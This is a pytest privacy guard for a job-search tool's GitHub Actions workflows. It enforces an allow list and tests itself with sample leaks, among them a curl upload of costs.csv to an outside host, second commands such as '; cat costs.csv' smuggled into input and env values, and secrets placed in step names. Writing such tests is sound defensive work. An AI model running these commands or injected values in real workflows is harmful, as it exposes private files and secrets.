"""Privacy guard for the GitHub workflows (offline).

Run reports, drafts and eval rows hold resume-based text, target employers and hand labels. On a
public repo anyone signed in to GitHub can download a run's uploaded files and read its logs, so
a workflow may not upload, publish or print them.

This is an allow list, not a list of known leaks. A workflow may use only the actions, action
inputs, shell lines, environment names, triggers and keys written down below. Anything new fails
here until someone reads it and adds it. So an upload step fails, and so does a cache step
pointed at the whole folder, a `cat` of a report, a release upload or a new third-party action.

What it does not cover: what the Python code itself prints (evals/test_log_privacy.py and
evals/test_summary.py do that), and the values someone types into a manual run's input boxes.
"""
import re
from pathlib import Path

import pytest
import yaml

ROOT = Path(__file__).resolve().parents[1]
WORKFLOW_DIR = ROOT / ".github" / "workflows"
WORKFLOWS = sorted([*WORKFLOW_DIR.glob("*.yml"), *WORKFLOW_DIR.glob("*.yaml")])

# --- the allow list -------------------------------------------------------------
TOP_KEYS = {"name", "on", "jobs", "permissions"}
TRIGGERS = {"push", "pull_request", "schedule", "workflow_dispatch"}   # never pull_request_target / workflow_run
JOB_KEYS = {"name", "runs-on", "timeout-minutes", "env", "defaults", "steps", "if", "needs", "permissions"}
STEP_KEYS = {"name", "id", "if", "uses", "with", "run", "env", "timeout-minutes", "continue-on-error"}   # no `shell`
RUNNERS = {"ubuntu-latest"}
# Action -> the inputs it may be given.
ACTIONS = {
    "actions/checkout": set(),
    "actions/setup-python": {"python-version"},
    "actions/cache/restore": {"path", "key", "restore-keys"},
    "actions/cache/save": {"path", "key"},
}
# The only file a cache step may store: posting ids already scored, no text.
CACHE_PATHS = {"data/seen.json"}
ENV_NAMES = {
    "ANTHROPIC_API_KEY", "NOTION_TOKEN", "NOTION_DATABASE_ID", "RESUME_MD", "LABELS_JSONL",
    "GMAIL_USER", "GMAIL_APP_PASSWORD", "REQUIRED", "LANE", "SCHED", "WN", "KL", "PL", "MIN", "EFF", "USD", "REV",
    "RADAR_MAX_SCORED", "RADAR_MAX_RUN_USD", "RADAR_FIT_THRESHOLD", "RADAR_MODEL_SCORE", "RADAR_MODEL_JUDGE",
    "COMPARE_MAX_USD", "PYTHONPATH",
}
# Text GitHub pastes into a shell line before the shell reads it (`${{ inputs.x }}`, `${{ env.X }}`)
# must not be able to start a second command.
PLAIN = re.compile(r"[\w .:-]*")
# Any "upload ... artifact" action, whoever publishes it. Checked on the raw text too, so a
# commented-out step is caught.
UPLOAD_ACTION = re.compile(r"upload-[\w-]*artifact", re.IGNORECASE)
# Workflows that run a lane or an eval and so must report counts.
REPORTING = ("radar-daily.yml", "kits.yml", "soq.yml", "inbox.yml", "eval.yml", "eval-harness.yml", "web-lanes.yml")
SUMMARY_LINE = re.compile(r'^python -m job_radar\.summary\b.* >> "\$GITHUB_STEP_SUMMARY"$')

# Every shell line the workflows may run, one per line. Spacing is ignored and any number matches
# any number, so changing a limit or a budget needs no edit here; any other change does.
# Before adding a line: can it print, copy, upload or publish reports/, costs.csv, evals/results/,
# labels, the resume or a secret? Then it does not belong in a workflow of a public repo.
SHELL_LINES = r'''
pip install -e .
pip install -e ".[dev]"
pip install -e . pytest
pytest -q
pytest -q --cov=job_radar --cov-fail-under=50
pytest -q tests examples -m "not llm_eval"
pytest -m live -v -s evals/test_live_eval.py
python -m evalh.run --n ${{ inputs.n }} --models ${{ inputs.models }} --judge ${{ inputs.judge }}
python evals/compare_models.py --models ${{ inputs.models }}
printf '%s' "$LABELS_JSONL" > evals/labels.jsonl
python -m job_radar run
python -m job_radar run --dry-run
python -m job_radar soq --write-notion --limit 12 --max-usd 6
python -m job_radar soq --write-notion --limit ${{ inputs.limit }} --max-usd ${{ inputs.max_usd }}
python -m job_radar kits $WN --limit $KL --min-score $MIN --max-usd $USD --effort $EFF $REV ${{ inputs.redo && '--redo' || '' }} ${{ inputs.label != '' && format('--label {0}', inputs.label) || '' }}
python -m job_radar prep $WN --limit $PL --min-score $MIN --effort $EFF --max-usd $USD
python -m job_radar sweep $WN --limit 150
python -m job_radar alerts --write-notion --days ${{ inputs.days || '2' }} --max-usd 6
python -m job_radar followups --max-send 5 --max-usd 3
python -m job_radar lane platform-scout --max-usd 1
python -m job_radar init-notion --check
python -m job_radar init-notion --parent "${{ inputs.parent_page }}" --title "${{ inputs.title }}"
python -m job_radar.summary >> "$GITHUB_STEP_SUMMARY"
python -m job_radar.summary --threshold "$RADAR_FIT_THRESHOLD" >> "$GITHUB_STEP_SUMMARY"
python -m job_radar.summary --evals evals/results >> "$GITHUB_STEP_SUMMARY"
python -m job_radar.summary --harness results >> "$GITHUB_STEP_SUMMARY"
missing=""
for v in ${{ env.REQUIRED }}; do [ -z "${!v}" ] && missing="$missing $v"; done
if [ -n "$missing" ]; then
echo "::error::Missing repo secrets:$missing — add them at Settings > Secrets and variables > Actions"; exit 1
fi
else
if [ -z "$GMAIL_USER" ] || [ -z "$GMAIL_APP_PASSWORD" ]; then
echo "::warning::GMAIL_USER / GMAIL_APP_PASSWORD not set yet; skipping inbox lanes."; echo "ok=false" >> "$GITHUB_OUTPUT"
else echo "ok=true" >> "$GITHUB_OUTPUT"; fi
[ -n "$NOTION_TOKEN" ] || { echo "::error::Add the NOTION_TOKEN secret first (Settings > Secrets and variables > Actions)"; exit 1; }
case "$NOTION_TOKEN" in ntn_*|secret_*) ;; *) echo "::error::NOTION_TOKEN doesn't look like a Notion integration token (ntn_... or secret_...)."; exit 1;; esac
if [ "${{ inputs.check }}" = "true" ]; then
[ -n "${{ inputs.parent_page }}" ] || { echo "::error::Paste the Notion page URL in the parent_page input (Share > Copy link)."; exit 1; }
echo "::notice::Copy the NOTION_DATABASE_ID line above into a repository secret of the same name."
k="$(printf '%s' "$ANTHROPIC_API_KEY" | tr -d '[:space:]')"
case "$k" in sk-ant-*) ;; *) echo "::error::ANTHROPIC_API_KEY doesn't look like a Claude API key (should start with sk-ant-). Re-paste only the key itself."; exit 1;; esac
code=$(curl -s -o /dev/null -w '%{http_code}' https://api.anthropic.com/v1/models \
-H "x-api-key: $k" -H "anthropic-version: 2023-06-01")
if [ "$code" = "401" ] || [ "$code" = "403" ]; then
echo "::error::ANTHROPIC_API_KEY was rejected ($code). Make a new key in the Claude Console and update the repo secret."; exit 1
if [ "${{ inputs.dry_run }}" = "true" ]; then
'''


def shell_lines(script: str) -> list[str]:
    """A script as comparable lines: no blank or comment lines, single spaces, numbers as N."""
    lines = (re.sub(r"\s+", " ", ln).strip() for ln in str(script).splitlines())
    return [re.sub(r"\d+(\.\d+)?", "N", ln) for ln in lines if ln and not ln.startswith("#")]


ALLOWED_SHELL = set(shell_lines(SHELL_LINES))


# --- the check ------------------------------------------------------------------
def _triggers(doc: dict) -> dict:
    on = doc.get("on", doc.get(True))          # YAML reads a bare `on:` key as the boolean True
    if isinstance(on, str):
        return {on: None}
    return dict.fromkeys(on) if isinstance(on, list) else dict(on or {})


def steps(doc: dict):
    for job_name, job in (doc.get("jobs") or {}).items():
        for i, step in enumerate((job or {}).get("steps") or []):
            yield f"{job_name} step {i + 1}", step


def _envs(doc: dict):
    """Every env block in the workflow."""
    yield "workflow", doc.get("env") or {}
    for name, job in (doc.get("jobs") or {}).items():
        yield name, (job or {}).get("env") or {}
    for where, step in steps(doc):
        yield where, step.get("env") or {}


def _writes(perms) -> bool:
    if perms in (None, {}, "read-all"):
        return False
    return not (isinstance(perms, dict) and all(v in ("read", "none") for v in perms.values()))


def problems(doc: dict) -> list[str]:
    """Everything in a workflow that is not on the allow list. Empty = fine."""
    out = [f"top-level key `{k}`" for k in doc if ("on" if k is True else k) not in TOP_KEYS]
    out += [f"trigger `{t}`" for t in _triggers(doc) if t not in TRIGGERS]
    for name, spec in ((_triggers(doc).get("workflow_dispatch") or {}).get("inputs") or {}).items():
        for value in [(spec or {}).get("default", ""), *((spec or {}).get("options") or [])]:
            if not PLAIN.fullmatch(str(value)):
                out.append(f"input `{name}`: default {value!r} is pasted into a shell line and is not plain text")
    if _writes(doc.get("permissions")):
        out.append("workflow permissions allow writing")
    if "${{" in str(doc.get("name", "")):
        out.append("workflow name is built from an expression")

    for where, env in _envs(doc):
        out += [f"{where}: env `{k}`" for k in env if k not in ENV_NAMES]

    for job_name, job in (doc.get("jobs") or {}).items():
        job = job or {}
        out += [f"{job_name}: job key `{k}`" for k in job if k not in JOB_KEYS]
        if job.get("runs-on") not in RUNNERS:
            out.append(f"{job_name}: runner {job.get('runs-on')!r}")
        if _writes(job.get("permissions")):
            out.append(f"{job_name}: permissions allow writing")
        defaults = job.get("defaults")
        if defaults is not None and not (set(defaults) == {"run"} and set(defaults["run"]) == {"working-directory"}
                                         and PLAIN.fullmatch(str(defaults["run"]["working-directory"]))):
            out.append(f"{job_name}: defaults {defaults!r}")
        if "${{" in str(job.get("name", "")):
            out.append(f"{job_name}: job name is built from an expression")

    for where, step in steps(doc):
        out += [f"{where}: step key `{k}`" for k in step if k not in STEP_KEYS]
        if "${{" in str(step.get("name", "")):
            out.append(f"{where}: step name is built from an expression (names are shown on the run page)")
        if ("uses" in step) == ("run" in step):
            out.append(f"{where}: a step needs exactly one of `uses` and `run`")
        if "uses" in step:
            action = str(step["uses"]).split("@")[0]
            given = step.get("with") or {}
            if action not in ACTIONS:
                out.append(f"{where}: action `{step['uses']}`")
                continue
            out += [f"{where}: {action} input `{k}`" for k in given if k not in ACTIONS[action]]
            if "cache" in action:
                paths = set(str(given.get("path", "")).split())
                if not paths or paths - CACHE_PATHS:
                    out.append(f"{where}: cache path {sorted(paths)}")
        for line in shell_lines(step.get("run", "")):
            if line not in ALLOWED_SHELL:
                out.append(f"{where}: shell line `{line}`")
        for name in re.findall(r"\$\{\{[^}]*\benv\.(\w+)", str(step.get("run", ""))):
            values = [env[name] for _, env in _envs(doc) if name in env]
            if not values or not all(isinstance(v, str) and PLAIN.fullmatch(v) for v in values):
                out.append(f"{where}: env `{name}` is pasted into a shell line and is not plain text")
    return out


def summary_writes(doc: dict) -> list[str]:
    """Every shell line that writes to the job summary page."""
    return [ln.strip() for _, step in steps(doc)
            for ln in str(step.get("run", "")).splitlines() if "GITHUB_STEP_SUMMARY" in ln]


# --- the real workflows ---------------------------------------------------------
def test_workflows_found():
    assert len(WORKFLOWS) >= 8


@pytest.mark.parametrize("path", WORKFLOWS, ids=lambda p: p.name)
def test_workflow_is_valid_yaml_with_jobs(path):
    doc = yaml.safe_load(path.read_text())
    assert isinstance(doc, dict) and doc.get("jobs"), f"{path.name} has no jobs"
    assert all(job.get("steps") for job in doc["jobs"].values())


@pytest.mark.parametrize("path", WORKFLOWS, ids=lambda p: p.name)
def test_workflow_uses_only_what_is_on_the_allow_list(path):
    found = problems(yaml.safe_load(path.read_text()))
    assert not found, (f"{path.name} does something nobody has reviewed: {found}. Run files and logs of a public "
                       "repo are readable by anyone signed in to GitHub. If the new step cannot print, upload or "
                       "publish reports, costs, eval rows, labels, the resume or a secret, add it to the allow "
                       "list at the top of evals/test_workflows.py.")


@pytest.mark.parametrize("path", WORKFLOWS, ids=lambda p: p.name)
def test_no_workflow_mentions_an_artifact_upload(path):
    assert not UPLOAD_ACTION.search(path.read_text()), (
        f"{path.name} mentions an artifact-upload action. Use `python -m job_radar.summary` instead.")


@pytest.mark.parametrize("name", REPORTING)
def test_reporting_workflows_publish_the_counts_summary(name):
    doc = yaml.safe_load((WORKFLOW_DIR / name).read_text())
    assert summary_writes(doc), f"{name} should end with `python -m job_radar.summary`"
    assert all(SUMMARY_LINE.match(line) for line in summary_writes(doc))
    summary_step = next(s for _, s in steps(doc) if "job_radar.summary" in str(s.get("run", "")))
    assert "always()" in str(summary_step.get("if", "")), f"{name}: the summary should run even after a failure"


def test_the_allow_list_has_no_leftovers():
    """An entry no workflow uses any more would quietly pre-approve a future step."""
    docs = [yaml.safe_load(p.read_text()) for p in WORKFLOWS]
    used_lines = {ln for d in docs for _, s in steps(d) for ln in shell_lines(s.get("run", ""))}
    used_env = {k for d in docs for _, env in _envs(d) for k in env}
    used_actions = {str(s["uses"]).split("@")[0] for d in docs for _, s in steps(d) if "uses" in s}
    used_paths = {p for d in docs for _, s in steps(d) if "cache" in str(s.get("uses", ""))
                  for p in str(s["with"]["path"]).split()}
    assert ALLOWED_SHELL == used_lines, sorted(ALLOWED_SHELL ^ used_lines)
    assert ENV_NAMES == used_env, sorted(ENV_NAMES ^ used_env)
    assert set(ACTIONS) == used_actions and CACHE_PATHS == used_paths


# --- the guard itself: prove it trips -------------------------------------------
def _wf(*extra_steps, **job_extra):
    """A small workflow that passes, plus the steps or job keys under test."""
    return {"name": "Radar", True: {"workflow_dispatch": None},
            "jobs": {"radar": {"runs-on": "ubuntu-latest", **job_extra, "steps": [
                {"uses": "actions/checkout@v4"},
                {"run": "pip install -e .\npython -m job_radar run"},
                *extra_steps]}}}


def test_the_small_workflow_passes():
    assert problems(_wf()) == []
    assert problems(_wf({"run": "python -m job_radar soq --write-notion --limit 20 --max-usd 7.5"})) == []
    assert problems(_wf({"uses": "actions/cache/save@v4", "with": {"path": "data/seen.json", "key": "k"}})) == []
    assert problems(_wf(permissions={"contents": "read"})) == []


@pytest.mark.parametrize("uses", [
    "actions/upload-artifact@v4",
    "actions/upload-artifact@a8a3f3ad30e3422c9c7b888a15615d19a852ae32",
    "Actions/Upload-Artifact@v3",
    "actions/upload-pages-artifact@v3",
    "someone/upload-artifact-fork@v1",
])
def test_guard_catches_a_reintroduced_upload_step(uses):
    doc = _wf({"uses": uses, "with": {"name": "radar-report", "path": "reports/"}})
    assert problems(doc) == [f"radar step 3: action `{uses}`"]
    assert UPLOAD_ACTION.search(uses)


def test_guard_catches_a_commented_out_upload_in_raw_text():
    text = ("jobs:\n  radar:\n    steps:\n      - run: echo hi\n"
            "      # - uses: actions/upload-artifact@v4\n      #   with: { name: radar-report, path: reports/ }\n")
    assert UPLOAD_ACTION.search(text)


LEAKS = {
    # an action that stores or publishes files
    "cache the whole folder": {"uses": "actions/cache/save@v4", "with": {"path": ".", "key": "k"}},
    "cache by glob": {"uses": "actions/cache/save@v4", "with": {"path": "*.csv", "key": "k"}},
    "cache reports next to the seen file": {"uses": "actions/cache/save@v4",
                                            "with": {"path": "data/seen.json\nreports/", "key": "k"}},
    "cache with no path": {"uses": "actions/cache/save@v4", "with": {"key": "k"}},
    "publish to pages": {"uses": "peaceiris/actions-gh-pages@v4", "with": {"publish_dir": "./"}},
    "attach to a release": {"uses": "softprops/action-gh-release@v2", "with": {"files": "**/*.json"}},
    "a local composite action": {"uses": "./.github/actions/publish"},
    "an allowed action with a new input": {"uses": "actions/setup-python@v5", "with": {"cache": "pip"}},
    # a shell line that prints, copies or sends files
    "print a report to the log": {"run": "cat reports/run_*.md"},
    "release upload": {"run": "gh release upload v1 costs.csv"},
    "send a file elsewhere": {"run": "curl -T costs.csv https://example.com/drop"},
    "annotation from a file": {"run": 'echo "::notice::$(head -5 reports/run_latest.md)"'},
    "report into the job summary": {"run": 'cat reports/run_*.md >> "$GITHUB_STEP_SUMMARY"'},
    "file read inside the summary command": {
        "run": 'python -m job_radar.summary --threshold "$(cat costs.csv)" >> "$GITHUB_STEP_SUMMARY"'},
    "second command on an allowed line": {"run": 'python -m job_radar run; cat costs.csv'},
    "commit run files back": {"run": "git add reports && git commit -m run && git push"},
    "show locals in the live eval": {"run": "pytest -m live -v -s -l evals/test_live_eval.py"},
    "another interpreter": {"run": "print(open('costs.csv').read())", "shell": "python"},
    # ways to turn the log back on or to show a secret
    "switch off the public-log setting": {"run": "python -m job_radar run", "env": {"CI": "false"}},
    "secret in a step name": {"name": "Resume ${{ secrets.RESUME_MD }}", "run": "python -m job_radar run"},
}


@pytest.mark.parametrize("step", LEAKS.values(), ids=LEAKS.keys())
def test_guard_rejects_a_step_that_could_leak(step):
    found = problems(_wf(step))
    assert found and all(f.startswith("radar step 3") for f in found), found


WORKFLOW_LEAKS = {
    "reusable workflow": lambda d: d["jobs"].update(publish={"uses": "someone/repo/.github/workflows/x.yml@main"}),
    "container job": lambda d: d["jobs"]["radar"].update(container="ghcr.io/someone/image"),
    "self-hosted runner": lambda d: d["jobs"]["radar"].update({"runs-on": "self-hosted"}),
    "write permissions": lambda d: d.update(permissions={"contents": "write"}),
    "write-all permissions": lambda d: d["jobs"]["radar"].update(permissions="write-all"),
    "pull_request_target trigger": lambda d: d.update({True: {"pull_request_target": None}}),
    "run name from an expression": lambda d: d.update({"run-name": "${{ secrets.RESUME_MD }}"}),
    "shell for every step": lambda d: d["jobs"]["radar"].update(defaults={"run": {"shell": "python"}}),
    "input default that starts a second command": lambda d: d.update({True: {"workflow_dispatch": {"inputs": {
        "limit": {"default": "5; cat costs.csv"}}}}}),
    "pasted env value that starts a second command": lambda d: (
        d["jobs"]["radar"].update(env={"REQUIRED": "RESUME_MD; cat costs.csv"}),
        d["jobs"]["radar"]["steps"].append(
            {"run": 'for v in ${{ env.REQUIRED }}; do [ -z "${!v}" ] && missing="$missing $v"; done'})),
    "pasted env value built from an expression": lambda d: (
        d["jobs"]["radar"].update(env={"REQUIRED": "${{ vars.ANYTHING }}"}),
        d["jobs"]["radar"]["steps"].append(
            {"run": 'for v in ${{ env.REQUIRED }}; do [ -z "${!v}" ] && missing="$missing $v"; done'})),
}


@pytest.mark.parametrize("change", WORKFLOW_LEAKS.values(), ids=WORKFLOW_LEAKS.keys())
def test_guard_rejects_a_workflow_setting_that_could_leak(change):
    doc = _wf()
    change(doc)
    assert problems(doc)


def test_shell_lines_ignore_spacing_comments_and_numbers():
    assert shell_lines("  python -m job_radar   soq --limit 12 --max-usd 6.5\n\n# note\n") == [
        "python -m job_radar soq --limit N --max-usd N"]
    assert shell_lines("cat costs.csv") == ["cat costs.csv"]
